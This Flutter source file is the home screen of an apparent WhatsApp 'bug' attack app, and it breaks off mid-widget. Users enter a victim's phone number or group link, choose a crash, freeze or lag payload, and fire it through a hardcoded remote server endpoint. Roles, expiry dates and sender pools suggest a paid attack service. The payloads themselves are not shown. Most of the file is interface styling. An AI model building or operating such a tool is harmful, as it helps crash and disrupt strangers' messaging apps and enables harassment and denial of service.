import 'dart:async';
import 'dart:convert';
import 'dart:ui';
import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;
import 'package:video_player/video_player.dart';

// ═══════════════════════════════════════════════════════════════
//  LIQUID GLASS PALETTE — Monochrome
// ═══════════════════════════════════════════════════════════════
class LG {
  static const bgMain       = Color(0xFF0A0A0C);
  static const bgSurface    = Color(0xFF14161A);

  static const glassLight   = Color(0x14FFFFFF);
  static const glassDark    = Color(0x0AFFFFFF);
  static const borderSoft   = Color(0x1AFFFFFF);
  static const borderMid    = Color(0x26FFFFFF);
  static const borderHard   = Color(0x33FFFFFF);

  static const textPrimary   = Color(0xFFF5F5F7);
  static const textSecondary = Color(0xFF9A9AA0);
  static const textDim       = Color(0xFF5A5A62);

  static const accentWhite   = Color(0xFFFFFFFF);
  static const accentGreen   = Color(0xFF86EFAC);
  static const accentRed     = Color(0xFFFF8A8A);
  static const accentGold    = Color(0xFFFFD34D);
  static const accentOrange  = Color(0xFFFFB86B);
  static const accentBlue    = Color(0xFF8AB4FF);
}

class HomePage extends StatefulWidget {
  final String username;
  final String password;
  final String sessionKey;
  final List<Map<String, dynamic>> listBug;
  final String role;
  final String expiredDate;

  const HomePage({
    super.key,
    required this.username,
    required this.password,
    required this.sessionKey,
    required this.listBug,
    required this.role,
    required this.expiredDate,
  });

  @override
  State<HomePage> createState() => _HomePageState();
}

class _HomePageState extends State<HomePage> with TickerProviderStateMixin {
  final targetController = TextEditingController();
  late AnimationController _pulseController;
  String selectedBugId = "";
  VideoPlayerController? _videoController;
  Timer? _videoResumeTimer;

  String _selectedBugMode = "number";
  String _senderMode = "private";
  int _privateSenderCount = 0;
  int _globalSenderCount = 0;

  bool _isSending = false;

  @override
  void initState() {
    super.initState();

    _videoController = VideoPlayerController.asset('assets/videos/bug.mp4')
      ..initialize().then((_) {
        if (!mounted) return;
        setState(() {});
        _videoController?.setVolume(0.0);
        _videoController?.setLooping(true);
        _videoController?.play();
      }).catchError((_) {});

    _pulseController = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 1500),
    )..repeat(reverse: true);

    if (widget.listBug.isNotEmpty) {
      final initialBugs = _getFilteredBugs();
      if (initialBugs.isNotEmpty) {
        selectedBugId = initialBugs[0]['bug_id'];
      }
    }

    _fetchSenderStats();
  }

  List<Map<String, dynamic>> _getFilteredBugs() {
    if (_selectedBugMode == "group") {
      return widget.listBug
          .where((b) => b['bug_id'].contains('_group'))
          .toList();
    } else {
      return widget.listBug
          .where((b) => !b['bug_id'].contains('_group'))
          .toList();
    }
  }

  Future<void> _fetchSenderStats() async {
    try {
      final res = await http.get(Uri.parse(
          "http://43.173.20.208/getSenderStats?key=${widget.sessionKey}"));
      if (res.statusCode == 200) {
        final data = jsonDecode(res.body);
        if (data['valid'] == true && mounted) {
          setState(() {
            _privateSenderCount = data['private'] ?? 0;
            _globalSenderCount = data['global'] ?? 0;
          });
        }
      }
    } catch (e) {
      debugPrint("Error fetching sender stats: $e");
    }
  }

  bool _onScrollNotification(ScrollNotification notification) {
    if (notification is ScrollStartNotification) {
      _videoResumeTimer?.cancel();
      _videoController?.pause();
    } else if (notification is ScrollEndNotification) {
      _videoResumeTimer?.cancel();
      _videoResumeTimer = Timer(const Duration(milliseconds: 220), () {
        if (mounted) _videoController?.play();
      });
    }
    return false;
  }

  @override
  void dispose() {
    _videoResumeTimer?.cancel();
    _videoController?.dispose();
    _pulseController.dispose();
    targetController.dispose();
    super.dispose();
  }

  String? formatPhoneNumber(String input) {
    final cleaned = input.replaceAll(RegExp(r'[^\d+]'), '');
    if (!cleaned.startsWith('+') || cleaned.length < 8) return null;
    return cleaned;
  }

  bool isValidGroupLink(String input) {
    return input.contains('chat.whatsapp.com') && input.contains('https://');
  }

  Future<void> _sendBug() async {
    final rawInput = targetController.text.trim();
    final key = widget.sessionKey;

    if (_selectedBugMode == "number") {
      final target = formatPhoneNumber(rawInput);
      if (target == null || key.isEmpty) {
        _showAlert("Invalid Number",
            "Gunakan nomor internasional (misal: +62, 1, 44), bukan 08xxx.",
            isError: true);
        return;
      }
    } else {
      if (!isValidGroupLink(rawInput)) {
        _showAlert("Invalid Link",
            "Masukkan link group WA yang valid (contoh: https://chat.whatsapp.com/...).",
            isError: true);
        return;
      }
    }

    final currentBugs = _getFilteredBugs();
    if (!currentBugs.any((b) => b['bug_id'] == selectedBugId)) {
      if (currentBugs.isNotEmpty) {
        setState(() {
          selectedBugId = currentBugs[0]['bug_id'];
        });
      } else {
        _showAlert("Error", "Tidak ada bug tersedia untuk mode ini.",
            isError: true);
        return;
      }
    }

    setState(() => _isSending = true);

    final effectiveSenderMode =
        widget.role == 'owner'
            ? _senderMode
            : 'private';

    try {
      final res = await http.get(Uri.parse(
          "http://43.173.20.208/sendBug?key=$key&target=$rawInput&bug=$selectedBugId&senderMode=$effectiveSenderMode"));
      final data = jsonDecode(res.body);

      if (data["cooldown"] == true) {
        _showAlert("⏳ Cooldown",
            "Tunggu beberapa saat sebelum mengirim lagi.", isError: true);
      } else if (data["valid"] == false) {
        _showAlert("❌ Key Invalid",
            "Sesi Anda tidak valid. Silakan login ulang.", isError: true);
      } else if (data["sended"] == false) {
        _showAlert("⚠️ Gagal",
            "Server sedang maintenance atau terjadi kegagalan.", isError: true);
      } else {
        _showAlert("✅ Berhasil", "Bug sukses dikirim ke target!",
            isError: false);
        targetController.clear();
        _fetchSenderStats();
      }
    } catch (_) {
      _showAlert("❌ Error",
          "Terjadi kesalahan pada sistem. Coba lagi nanti.", isError: true);
    } finally {
      if (mounted) setState(() => _isSending = false);
    }
  }

  // ═══════════════════════════════════════════════════════════
  //  POPUP — LIQUID GLASS
  // ═══════════════════════════════════════════════════════════
  void _showAlert(String title, String msg, {bool isError = true}) {
    if (!mounted) return;

    final accentColor = isError ? LG.accentRed : LG.accentGreen;
    final iconData =
        isError ? Icons.error_outline_rounded : Icons.check_circle_outline;

    showGeneralDialog(
      context: context,
      barrierDismissible: true,
      barrierLabel: '',
      barrierColor: Colors.black.withValues(alpha: 0.7),
      transitionDuration: const Duration(milliseconds: 300),
      transitionBuilder: (_, anim, __, child) => ScaleTransition(
        scale: CurvedAnimation(parent: anim, curve: Curves.easeOutBack),
        child: FadeTransition(opacity: anim, child: child),
      ),
      pageBuilder: (ctx, _, __) => Dialog(
        backgroundColor: Colors.transparent,
        insetPadding: const EdgeInsets.symmetric(horizontal: 24),
        child: ClipRRect(
          borderRadius: BorderRadius.circular(24),
          child: BackdropFilter(
            filter: ImageFilter.blur(sigmaX: 40, sigmaY: 40),
            child: Container(
              padding: const EdgeInsets.all(24),
              decoration: BoxDecoration(
                gradient: LinearGradient(
                  begin: Alignment.topLeft,
                  end: Alignment.bottomRight,
                  colors: [
                    Colors.white.withValues(alpha: 0.12),
                    Colors.white.withValues(alpha: 0.04),
                  ],
                ),
                borderRadius: BorderRadius.circular(24),
                border: Border.all(
                  color: Colors.white.withValues(alpha: 0.18),
                  width: 1.2,
                ),
                boxShadow: [
                  BoxShadow(
                    color: Colors.black.withValues(alpha: 0.6),
                    blurRadius: 40,
                    offset: const Offset(0, 15),
                  ),
                ],
              ),
              child: Column(
                mainAxisSize: MainAxisSize.min,
                children: [
                  Container(
                    width: 68,
                    height: 68,
                    decoration: BoxDecoration(
                      shape: BoxShape.circle,
                      gradient: LinearGradient(
                        begin: Alignment.topLeft,
                        end: Alignment.bottomRight,
                        colors: [
                          Colors.white.withValues(alpha: 0.15),
                          Colors.white.withValues(alpha: 0.05),
                        ],
                      ),
                      border: Border.all(
                        color: Colors.white.withValues(alpha: 0.20),
                        width: 1.2,
                      ),
                      boxShadow: [
                        BoxShadow(
                          color: accentColor.withValues(alpha: 0.20),
                          blurRadius: 25,
                        ),
                      ],
                    ),
                    child: Center(
                      child: Icon(iconData, color: accentColor, size: 30),
                    ),
                  ),
                  const SizedBox(height: 16),
                  Text(
                    title,
                    textAlign: TextAlign.center,
                    style: const TextStyle(
                      color: LG.textPrimary,
                      fontSize: 17,
                      fontWeight: FontWeight.w800,
                      letterSpacing: 0.5,
                    ),
                  ),
                  const SizedBox(height: 10),
                  Text(
                    msg,
                    textAlign: TextAlign.center,
                    style: const TextStyle(
                      color: LG.textSecondary,
                      fontSize: 13,
                      height: 1.5,
                      fontWeight: FontWeight.w500,
                    ),
                  ),
                  const SizedBox(height: 22),
                  SizedBox(
                    width: double.infinity,
                    height: 48,
                    child: ClipRRect(
                      borderRadius: BorderRadius.circular(14),
                      child: BackdropFilter(
                        filter: ImageFilter.blur(sigmaX: 10, sigmaY: 10),
                        child: ElevatedButton(
                          onPressed: () => Navigator.pop(ctx),
                          style: ElevatedButton.styleFrom(
                            backgroundColor:
                                Colors.white.withValues(alpha: 0.12),
                            foregroundColor: LG.textPrimary,
                            shape: RoundedRectangleBorder(
                              borderRadius: BorderRadius.circular(14),
                              side: BorderSide(
                                color: Colors.white.withValues(alpha: 0.25),
                                width: 1.2,
                              ),
                            ),
                            elevation: 0,
                          ),
                          child: const Text(
                            "CLOSE",
                            style: TextStyle(
                              color: LG.textPrimary,
                              fontWeight: FontWeight.w800,
                              letterSpacing: 2,
                              fontSize: 13,
                            ),
                          ),
                        ),
                      ),
                    ),
                  ),
                ],
              ),
            ),
          ),
        ),
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  BUILD
  // ═══════════════════════════════════════════════════════════
  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: LG.bgMain,
      body: Stack(
        children: [
          // Ambient blobs
          Positioned(
            top: -100,
            right: -80,
            child: Container(
              width: 300,
              height: 300,
              decoration: BoxDecoration(
                shape: BoxShape.circle,
                gradient: RadialGradient(
                  colors: [
                    Colors.white.withValues(alpha: 0.05),
                    Colors.transparent,
                  ],
                ),
              ),
            ),
          ),
          Positioned(
            bottom: -100,
            left: -100,
            child: Container(
              width: 320,
              height: 320,
              decoration: BoxDecoration(
                shape: BoxShape.circle,
                gradient: RadialGradient(
                  colors: [
                    Colors.white.withValues(alpha: 0.03),
                    Colors.transparent,
                  ],
                ),
              ),
            ),
          ),

          SafeArea(
            child: NotificationListener<ScrollNotification>(
              onNotification: _onScrollNotification,
              child: SingleChildScrollView(
                physics: const BouncingScrollPhysics(),
                padding:
                    const EdgeInsets.symmetric(horizontal: 16, vertical: 16),
                child: Column(
                  crossAxisAlignment: CrossAxisAlignment.stretch,
                  children: [
                    _buildTopHeader(),
                    const SizedBox(height: 16),
                    _buildVideoBox(),
                    const SizedBox(height: 16),
                    _buildTargetModeSelector(),
                    const SizedBox(height: 16),
                    _buildTargetInput(),
                    const SizedBox(height: 16),
                    _buildBugSelector(),
                    const SizedBox(height: 20),
                    _buildSenderConfig(),
                    const SizedBox(height: 24),
                    _buildSendButton(),
                    const SizedBox(height: 20),
                  ],
                ),
              ),
            ),
          ),
        ],
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  TOP HEADER
  // ═══════════════════════════════════════════════════════════
  Widget _buildTopHeader() {
    return ClipRRect(
      borderRadius: BorderRadius.circular(16),
      child: BackdropFilter(
        filter: ImageFilter.blur(sigmaX: 20, sigmaY: 20),
        child: Container(
          padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 12),
          decoration: BoxDecoration(
            gradient: LinearGradient(
              begin: Alignment.topLeft,
              end: Alignment.bottomRight,
              colors: [
                Colors.white.withValues(alpha: 0.10),
                Colors.white.withValues(alpha: 0.03),
              ],
            ),
            borderRadius: BorderRadius.circular(16),
            border: Border.all(
              color: Colors.white.withValues(alpha: 0.15),
              width: 1,
            ),
          ),
          child: Row(
            children: [
              Container(
                padding: const EdgeInsets.all(8),
                decoration: BoxDecoration(
                  shape: BoxShape.circle,
                  color: Colors.white.withValues(alpha: 0.08),
                  border: Border.all(
                    color: Colors.white.withValues(alpha: 0.15),
                    width: 1,
                  ),
                ),
                child: const Icon(Icons.person_outline_rounded,
                    color: LG.textPrimary, size: 18),
              ),
              const SizedBox(width: 12),
              Expanded(
                child: Column(
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    Text(
                      widget.username.toUpperCase(),
                      style: const TextStyle(
                        color: LG.textPrimary,
                        fontWeight: FontWeight.w800,
                        fontSize: 14,
                        letterSpacing: 1,
                      ),
                    ),
                    const SizedBox(height: 5),
                    Row(
                      children: [
                        Container(
                          padding: const EdgeInsets.symmetric(
                              horizontal: 7, vertical: 3),
                          decoration: BoxDecoration(
                            color: Colors.white.withValues(alpha: 0.08),
                            borderRadius: BorderRadius.circular(6),
                            border: Border.all(
                              color: Colors.white.withValues(alpha: 0.15),
                              width: 1,
                            ),
                          ),
                          child: Text(
                            widget.role.toUpperCase(),
                            style: const TextStyle(
                              color: LG.textPrimary,
                              fontSize: 9,
                              fontWeight: FontWeight.w800,
                              letterSpacing: 1,
                            ),
                          ),
                        ),
                        const SizedBox(width: 8),
                        Flexible(
                          child: Text(
                            "Exp: ${widget.expiredDate}",
                            style: const TextStyle(
                              color: LG.textSecondary,
                              fontSize: 10,
                              fontWeight: FontWeight.w600,
                            ),
                            overflow: TextOverflow.ellipsis,
                          ),
                        ),
                      ],
                    ),
                  ],
                ),
              ),
              Container(
                padding:
                    const EdgeInsets.symmetric(horizontal: 10, vertical: 5),
                decoration: BoxDecoration(
                  color: Colors.white.withValues(alpha: 0.08),
                  borderRadius: BorderRadius.circular(8),
                  border: Border.all(
                    color: Colors.white.withValues(alpha: 0.15),
                    width: 1,
                  ),
                ),
                child: Row(
                  children: [
                    AnimatedBuilder(
                      animation: _pulseController,
                      builder: (_, __) => Container(
                        width: 7,
                        height: 7,
                        decoration: BoxDecoration(
                          color: LG.accentGreen.withValues(
                              alpha: 0.3 + _pulseController.value * 0.7),
                          shape: BoxShape.circle,
                        ),
                      ),
                    ),
                    const SizedBox(width: 6),
                    const Text(
                      "LIVE",
                      style: TextStyle(
                        color: LG.textPrimary,
                        fontSize: 10,
                        fontWeight: FontWeight.w800,
                        letterSpacing: 1.5,
                      ),
                    ),
                  ],
                ),
              ),
            ],
          ),
        ),
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  VIDEO BOX
  // ═══════════════════════════════════════════════════════════
  Widget _buildVideoBox() {
    return Container(
      height: 200,
      width: double.infinity,
      decoration: BoxDecoration(
        color: Colors.black,
        borderRadius: BorderRadius.circular(20),
        border: Border.all(
          color: Colors.white.withValues(alpha: 0.15),
          width: 1,
        ),
        boxShadow: [
          BoxShadow(
            color: Colors.black.withValues(alpha: 0.5),
            blurRadius: 25,
            offset: const Offset(0, 10),
          ),
        ],
      ),
      child: ClipRRect(
        borderRadius: BorderRadius.circular(20),
        child: _videoController != null &&
                _videoController!.value.isInitialized
            ? SizedBox.expand(
                child: FittedBox(
                  fit: BoxFit.cover,
                  child: SizedBox(
                    width: _videoController!.value.size.width,
                    height: _videoController!.value.size.height,
                    child: RepaintBoundary(
                    child: VideoPlayer(_videoController!),
                  ),
                  ),
                ),
              )
            : Container(
                color: Colors.white.withValues(alpha: 0.03),
                child: const Center(
                  child: Icon(Icons.shield_outlined,
                      color: LG.textDim, size: 64),
                ),
              ),
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  TARGET MODE SELECTOR
  // ═══════════════════════════════════════════════════════════
  Widget _buildTargetModeSelector() {
    final isNumber = _selectedBugMode == "number";
    return ClipRRect(
      borderRadius: BorderRadius.circular(14),
      child: BackdropFilter(
        filter: ImageFilter.blur(sigmaX: 15, sigmaY: 15),
        child: Container(
          padding: const EdgeInsets.all(4),
          decoration: BoxDecoration(
            color: Colors.white.withValues(alpha: 0.05),
            borderRadius: BorderRadius.circular(14),
            border: Border.all(
              color: Colors.white.withValues(alpha: 0.12),
              width: 1,
            ),
          ),
          child: Row(
            children: [
              Expanded(
                child: _modeBtn(
                  label: "BUG NOMOR",
                  icon: Icons.phone_android_rounded,
                  active: isNumber,
                  onTap: () {
                    setState(() {
                      _selectedBugMode = "number";
                      targetController.clear();
                      final newBugs = _getFilteredBugs();
                      if (newBugs.isNotEmpty) {
                        selectedBugId = newBugs[0]['bug_id'];
                      }
                    });
                  },
                ),
              ),
              const SizedBox(width: 4),
              Expanded(
                child: _modeBtn(
                  label: "BUG GROUP",
                  icon: Icons.groups_rounded,
                  active: !isNumber,
                  onTap: () {
                    setState(() {
                      _selectedBugMode = "group";
                      targetController.clear();
                      final newBugs = _getFilteredBugs();
                      if (newBugs.isNotEmpty) {
                        selectedBugId = newBugs[0]['bug_id'];
                      }
                    });
                  },
                ),
              ),
            ],
          ),
        ),
      ),
    );
  }

  Widget _modeBtn({
    required String label,
    required IconData icon,
    required bool active,
    required VoidCallback onTap,
  }) {
    return GestureDetector(
      onTap: onTap,
      child: AnimatedContainer(
        duration: const Duration(milliseconds: 200),
        padding: const EdgeInsets.symmetric(vertical: 12),
        decoration: BoxDecoration(
          gradient: active
              ? LinearGradient(
                  begin: Alignment.topLeft,
                  end: Alignment.bottomRight,
                  colors: [
                    Colors.white.withValues(alpha: 0.20),
                    Colors.white.withValues(alpha: 0.08),
                  ],
                )
              : null,
          color: active ? null : Colors.transparent,
          borderRadius: BorderRadius.circular(11),
          border: Border.all(
            color: active
                ? Colors.white.withValues(alpha: 0.25)
                : Colors.transparent,
            width: 1,
          ),
        ),
        child: Row(
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            Icon(icon,
                size: 16,
                color: active ? LG.textPrimary : LG.textSecondary),
            const SizedBox(width: 8),
            Text(
              label,
              style: TextStyle(
                color: active ? LG.textPrimary : LG.textSecondary,
                fontSize: 11,
                fontWeight: FontWeight.w800,
                letterSpacing: 1,
              ),
            ),
          ],
        ),
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  TARGET INPUT
  // ═══════════════════════════════════════════════════════════
  Widget _buildTargetInput() {
    return Column(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        Row(
          children: [
            Container(width: 3, height: 16, color: LG.textPrimary),
            const SizedBox(width: 8),
            Text(
              _selectedBugMode == "number"
                  ? "NOMOR TARGET"
                  : "LINK GROUP TARGET",
              style: const TextStyle(
                color: LG.textPrimary,
                fontSize: 11,
                fontWeight: FontWeight.w800,
                letterSpacing: 1.2,
              ),
            ),
          ],
        ),
        const SizedBox(height: 8),
        ClipRRect(
          borderRadius: BorderRadius.circular(14),
          child: BackdropFilter(
            filter: ImageFilter.blur(sigmaX: 15, sigmaY: 15),
            child: Container(
              decoration: BoxDecoration(
                color: Colors.white.withValues(alpha: 0.05),
                borderRadius: BorderRadius.circular(14),
                border: Border.all(
                  color: Colors.white.withValues(alpha: 0.12),
                  width: 1,
                ),
              ),
              child: TextField(
                controller: targetController,
                style: const TextStyle(
                  color: LG.textPrimary,
                  fontSize: 13,
                  fontWeight: FontWeight.w600,
                ),
                cursorColor: LG.textPrimary,
                keyboardType: _selectedBugMode == "number"
                    ? TextInputType.phone
                    : TextInputType.url,
                decoration: InputDecoration(
                  hintText: _selectedBugMode == "number"
                      ? "Contoh: +62812xxxxxxxxx"
                      : "Contoh: https://chat.whatsapp.com/...",
                  hintStyle: const TextStyle(
                    color: LG.textDim,
                    fontSize: 12,
                    fontWeight: FontWeight.w500,
                  ),
                  prefixIcon: Icon(
                    _selectedBugMode == "number"
                        ? Icons.phone_android_rounded
                        : Icons.link_rounded,
                    color: LG.textSecondary,
                    size: 18,
                  ),
                  contentPadding: const EdgeInsets.symmetric(
                      vertical: 14, horizontal: 16),
                  border: InputBorder.none,
                  enabledBorder: InputBorder.none,
                  focusedBorder: InputBorder.none,
                ),
              ),
            ),
          ),
        ),
      ],
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  BUG SELECTOR — HORIZONTAL SCROLL CARDS (NEW!)
  // ═══════════════════════════════════════════════════════════
  Widget _buildBugSelector() {
    final availableBugs = _getFilteredBugs();

    return Column(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        // Header
        Row(
          children: [
            Container(width: 3, height: 16, color: LG.textPrimary),
            const SizedBox(width: 8),
            const Text(
              "PILIH PAYLOAD BUG",
              style: TextStyle(
                color: LG.textPrimary,
                fontSize: 11,
                fontWeight: FontWeight.w800,
                letterSpacing: 1.2,
              ),
            ),
            const Spacer(),
            if (availableBugs.isNotEmpty)
              Container(
                padding:
                    const EdgeInsets.symmetric(horizontal: 8, vertical: 3),
                decoration: BoxDecoration(
                  color: Colors.white.withValues(alpha: 0.08),
                  borderRadius: BorderRadius.circular(6),
                  border: Border.all(
                    color: Colors.white.withValues(alpha: 0.15),
                    width: 1,
                  ),
                ),
                child: Text(
                  "${availableBugs.length} BUG",
                  style: const TextStyle(
                    color: LG.textSecondary,
                    fontSize: 9,
                    fontWeight: FontWeight.w800,
                    letterSpacing: 1,
                  ),
                ),
              ),
          ],
        ),
        const SizedBox(height: 10),

        // Horizontal scroll
        if (availableBugs.isEmpty)
          ClipRRect(
            borderRadius: BorderRadius.circular(14),
            child: BackdropFilter(
              filter: ImageFilter.blur(sigmaX: 15, sigmaY: 15),
              child: Container(
                padding: const EdgeInsets.all(20),
                decoration: BoxDecoration(
                  color: Colors.white.withValues(alpha: 0.05),
                  borderRadius: BorderRadius.circular(14),
                  border: Border.all(
                    color: Colors.white.withValues(alpha: 0.12),
                    width: 1,
                  ),
                ),
                child: const Center(
                  child: Text(
                    "TIDAK ADA BUG TERSEDIA",
                    style: TextStyle(
                      color: LG.textDim,
                      fontSize: 12,
                      fontWeight: FontWeight.w700,
                      letterSpacing: 1.5,
                    ),
                  ),
                ),
              ),
            ),
          )
        else
          SizedBox(
            height: 90,
            child: ListView.separated(
              scrollDirection: Axis.horizontal,
              physics: const BouncingScrollPhysics(),
              padding: const EdgeInsets.symmetric(vertical: 2),
              itemCount: availableBugs.length,
              separatorBuilder: (_, __) => const SizedBox(width: 10),
              itemBuilder: (context, index) {
                final bug = availableBugs[index];
                final isSelected = bug['bug_id'] == selectedBugId;
                return _buildBugCard(bug, isSelected);
              },
            ),
          ),
      ],
    );
  }

  Widget _buildBugCard(Map<String, dynamic> bug, bool isSelected) {
    final bugName =
        (bug['bug_name'] ?? bug['bug_id']).toString().toUpperCase();
    final bugId = bug['bug_id'].toString();

    // Warna icon sesuai jenis bug (opsional, subtle)
    Color accentColor = LG.accentBlue;
    if (bugId.contains('group')) {
      accentColor = LG.accentOrange;
    } else if (bugId.contains('call') || bugId.contains('crash')) {
      accentColor = LG.accentRed;
    } else if (bugId.contains('freeze') || bugId.contains('lag')) {
      accentColor = LG.accentGold;
    }

    return GestureDetector(
      onTap: () {
        setState(() {
          selectedBugId = bugId;
        });
      },
      child: AnimatedContainer(
        duration: const Duration(milliseconds: 200),
        width: 180,
        padding: const EdgeInsets.all(12),
        decoration: BoxDecoration(
          gradient: isSelected
              ? LinearGradient(
                  begin: Alignment.topLeft,
                  end: Alignment.bottomRight,
                  colors: [
                    Colors.white.withValues(alpha: 0.20),
                    Colors.white.withValues(alpha: 0.08),
                  ],
                )
              : LinearGradient(
                  begin: Alignment.topLeft,
                  end: Alignment.bottomRight,
                  colors: [
                    Colors.white.withValues(alpha: 0.05),
                    Colors.white.withValues(alpha: 0.02),
                  ],
                ),
          borderRadius: BorderRadius.circular(14),
          border: Border.all(
            color: isSelected
                ? Colors.white.withValues(alpha: 0.35)
                : Colors.white.withValues(alpha: 0.10),
            width: isSelected ? 1.5 : 1,
          ),
          boxShadow: isSelected
              ? [
                  BoxShadow(
                    color: Colors.white.withValues(alpha: 0.08),
                    blurRadius: 15,
                  ),
                ]
              : [],
        ),
        child: Column(
          crossAxisAlignment: CrossAxisAlignment.start,
          mainAxisAlignment: MainAxisAlignment.spaceBetween,
          children: [
            // Row 1: Icon + badge selected
            Row(
              mainAxisAlignment: MainAxisAlignment.spaceBetween,
              children: [
                Container(
                  width: 32,
                  height: 32,
                  decoration: BoxDecoration(
                    shape: BoxShape.circle,
                    color: Colors.white.withValues(alpha: 0.08),
                    border: Border.all(
                      color: isSelected
                          ? accentColor.withValues(alpha: 0.50)
                          : Colors.white.withValues(alpha: 0.15),
                      width: 1.2,
                    ),
                  ),
                  child: Icon(
                    _getBugIcon(bugId),
                    color: isSelected ? accentColor : LG.textSecondary,
                    size: 16,
                  ),
                ),
                if (isSelected)
                  Container(
                    padding: const EdgeInsets.all(3),
                    decoration: BoxDecoration(
                      color: LG.textPrimary,
                      shape: BoxShape.circle,
                    ),
                    child: const Icon(Icons.check,
                        color: Colors.black, size: 10),
                  ),
              ],
            ),
            const SizedBox(height: 6),

            // Row 2: Nama bug
            Text(
              bugName,
              style: TextStyle(
                color: isSelected ? LG.textPrimary : LG.textSecondary,
                fontSize: 11,
                fontWeight: FontWeight.w800,
                letterSpacing: 0.5,
                height: 1.2,
              ),
              maxLines: 2,
              overflow: TextOverflow.ellipsis,
            ),
          ],
        ),
      ),
    );
  }

  IconData _getBugIcon(String bugId) {
    final id = bugId.toLowerCase();
    if (id.contains('call')) return Icons.call_rounded;
    if (id.contains('crash')) return Icons.flash_on_rounded;
    if (id.contains('freeze') || id.contains('lag')) return Icons.ac_unit_rounded;
    if (id.contains('group')) return Icons.groups_rounded;
    if (id.contains('blank')) return Icons.blur_on_rounded;
    if (id.contains('delay')) return Icons.hourglass_empty_rounded;
    if (id.contains('vcard') || id.contains('contact')) return Icons.contact_page_rounded;
    if (id.contains('button') || id.contains('ui')) return Icons.touch_app_rounded;
    if (id.contains('force')) return Icons.gavel_rounded;
    if (id.contains('session')) return Icons.link_off_rounded;
    if (id.contains('sticker')) return Icons.emoji_emotions_rounded;
    if (id.contains('xhtml') || id.contains('html')) return Icons.code_rounded;
    if (id.contains('image') || id.contains('photo')) return Icons.image_rounded;
    if (id.contains('audio') || id.contains('voice')) return Icons.audiotrack_rounded;
    return Icons.bug_report_rounded;
  }

  // ═══════════════════════════════════════════════════════════
  //  SENDER CONFIG
  // ═══════════════════════════════════════════════════════════
  Widget _buildSenderConfig() {
    final isRoleAllowed = widget.role == 'owner';

    return Stack(
      clipBehavior: Clip.none,
      children: [
        ClipRRect(
          borderRadius: BorderRadius.circular(16),
          child: BackdropFilter(
            filter: ImageFilter.blur(sigmaX: 20, sigmaY: 20),
            child: Container(
              padding: const EdgeInsets.all(14),
              decoration: BoxDecoration(
                gradient: LinearGradient(
                  begin: Alignment.topLeft,
                  end: Alignment.bottomRight,
                  colors: [
                    Colors.white.withValues(alpha: 0.10),
                    Colors.white.withValues(alpha: 0.03),
                  ],
                ),
                borderRadius: BorderRadius.circular(16),
                border: Border.all(
                  color: Colors.white.withValues(alpha: 0.15),
                  width: 1,
                ),
              ),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Row(
                    children: [
                      Container(
                        padding: const EdgeInsets.all(7),
                        decoration: BoxDecoration(
                          color: Colors.white.withValues(alpha: 0.08),
                          borderRadius: BorderRadius.circular(9),
                          border: Border.all(
                            color: Colors.white.withValues(alpha: 0.15),
                            width: 1,
                          ),
                        ),
                        child: const Icon(Icons.tune_rounded,
                            color: LG.textPrimary, size: 16),
                      ),
                      const SizedBox(width: 10),
                      const Expanded(
                        child: Column(
                          crossAxisAlignment: CrossAxisAlignment.start,
                          children: [
                            Text(
                              "SENDER CONFIG",
                              style: TextStyle(
                                color: LG.textPrimary,
                                fontSize: 13,
                                fontWeight: FontWeight.w800,
                                letterSpacing: 1,
                              ),
                            ),
                            SizedBox(height: 2),
                            Text(
                              "Pilih sumber nomor pengirim",
                              style: TextStyle(
                                color: LG.textSecondary,
                                fontSize: 10,
                                fontWeight: FontWeight.w500,
                              ),
                            ),
                          ],
                        ),
                      ),
                      GestureDetector(
                        onTap: _fetchSenderStats,
                        child: Container(
                          padding: const EdgeInsets.all(7),
                          decoration: BoxDecoration(
                            color: Colors.white.withValues(alpha: 0.08),
                            borderRadius: BorderRadius.circular(9),
                            border: Border.all(
                              color: Colors.white.withValues(alpha: 0.15),
                              width: 1,
                            ),
                          ),
                          child: const Icon(Icons.refresh_rounded,
                              color: LG.textPrimary, size: 16),
                        ),
                      ),
                    ],
                  ),
                  const SizedBox(height: 14),
                  Row(
                    children: [
                      Expanded(
                        child: _senderCard(
                          label: "GLOBAL",
                          count: _globalSenderCount,
                          icon: Icons.cell_tower_rounded,
                          isSelected: _senderMode == 'global',
                          isLocked: !isRoleAllowed,
                          onTap: isRoleAllowed
                              ? () => setState(() => _senderMode = 'global')
                              : null,
                        ),
                      ),
                      const SizedBox(width: 12),
                      Expanded(
                        child: _senderCard(
                          label: "PRIVATE",
                          count: _privateSenderCount,
                          icon: Icons.person_pin_rounded,
                          isSelected: _senderMode == 'private',
                          isLocked: false,
                          onTap: () =>
                              setState(() => _senderMode = 'private'),
                        ),
                      ),
                    ],
                  ),
                ],
              ),
            ),
          ),
        ),
        Positioned(
          top: -9,
          right: 14,
          child: Container(
            padding:
                const EdgeInsets.symmetric(horizontal: 10, vertical: 3),
            decoration: BoxDecoration(
              color: LG.bgSurface,
              borderRadius: BorderRadius.circular(6),
              border: Border.all(
                color: Colors.white.withValues(alpha: 0.15),
                width: 1,
              ),
            ),
            child: const Text(
              "GATEWAY CONFIG",
              style: TextStyle(
                color: LG.textSecondary,
                fontSize: 8,
                fontWeight: FontWeight.w800,
                letterSpacing: 1.2,
              ),
            ),
          ),
        ),
      ],
    );
  }

  Widget _senderCard({
    required String label,
    required int count,
    required IconData icon,
    required bool isSelected,
    required bool isLocked,
    required VoidCallback? onTap,
  }) {
    return Opacity(
      opacity: isLocked ? 0.5 : 1.0,
      child: GestureDetector(
        onTap: onTap,
        child: AnimatedContainer(
          duration: const Duration(milliseconds: 200),
          height: 95,
          padding: const EdgeInsets.all(10),
          decoration: BoxDecoration(
            gradient: isSelected
                ? LinearGradient(
                    begin: Alignment.topLeft,
